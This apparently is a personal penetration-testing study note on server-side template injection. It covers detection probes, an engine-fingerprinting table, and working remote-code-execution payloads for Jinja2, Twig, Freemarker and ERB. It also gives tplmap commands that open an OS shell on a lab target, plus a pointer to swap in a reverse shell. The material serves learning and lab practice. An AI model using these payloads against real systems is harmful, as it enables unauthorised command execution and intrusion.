---
tags: [web]
---
# Server-Side Template Injection (SSTI)

> User input rendered *as a template* by the server → arbitrary expressions → RCE.
> Related: [[Web MOC]] · [[Command Injection]] · [[Reverse and Bind Shells]]

## The mechanism
Web frameworks use template engines (Jinja2, Twig, Freemarker, Velocity, ERB, Handlebars) to build HTML. If the
app puts *your input into the template string* rather than passing it as data, the engine evaluates it:
```python
render_template_string("Hello " + name)     # name = "{{7*7}}"  → "Hello 49"
```
That evaluation gives you access to the language's objects → file read, command execution.

## Detect
Send a math/expression probe in every reflected field and see if it's *evaluated*:
```
{{7*7}}      ${7*7}      #{7*7}      <%= 7*7 %>      ${{7*7}}      {{7*'7'}}
```
- `49` back → Jinja2/Twig-style. `7777777` → Twig `{{7*'7'}}`. Use the classic **detection polyglot**:
  `${{<%[%'"}}%\` — errors/reflections narrow the engine.

## Identify the engine (branch the payload)
```
{{7*7}} = 49 and {{7*'7'}} = 7777777   → Jinja2 (Python) or Twig (PHP)
{{7*7}} = 49 and {{7*'7'}} errors      → likely Jinja2
${7*7} = 49                            → Freemarker / Velocity (Java) / Smarty
#{7*7} = 49                            → Ruby ERB-ish / Thymeleaf
<%= 7*7 %> = 49                        → ERB (Ruby)
```
Use PortSwigger's SSTI decision tree, or **`tplmap`** to automate detection+exploitation.

## Exploit → RCE by engine
**Jinja2 (Python/Flask):**
```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}    # find a class that runs commands, then call it
```
**Twig (PHP):**
```
{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}
{{ ['id']|filter('system') }}
```
**Freemarker (Java):**
```
${"freemarker.template.utility.Execute"?new()("id")}
```
**ERB (Ruby):**
```
<%= `id` %>       <%= system("id") %>
```
**Velocity / Smarty / others** — look up the engine-specific gadget.

Then swap `id` for a reverse shell command. → [[Reverse and Bind Shells]]

## Automate
```bash
tplmap -u 'http://box.htb/page?name=*'          # detect
tplmap -u 'http://box.htb/page?name=*' --os-shell   # RCE
```
(Understand the manual payload too — tplmap isn't always available/allowed.)

## Pitfalls  #rabbit-hole
- Confusing SSTI with XSS: `{{7*7}}`→`49` (server evaluated) is SSTI; `<script>` reflected but not evaluated is
  XSS. → [[Cross-Site Scripting]]
- Wrong engine → payloads silently fail. Fingerprint before firing gadgets.
- Sandboxed engines (some Jinja configs) block `os` → find an unblocked subclass gadget.
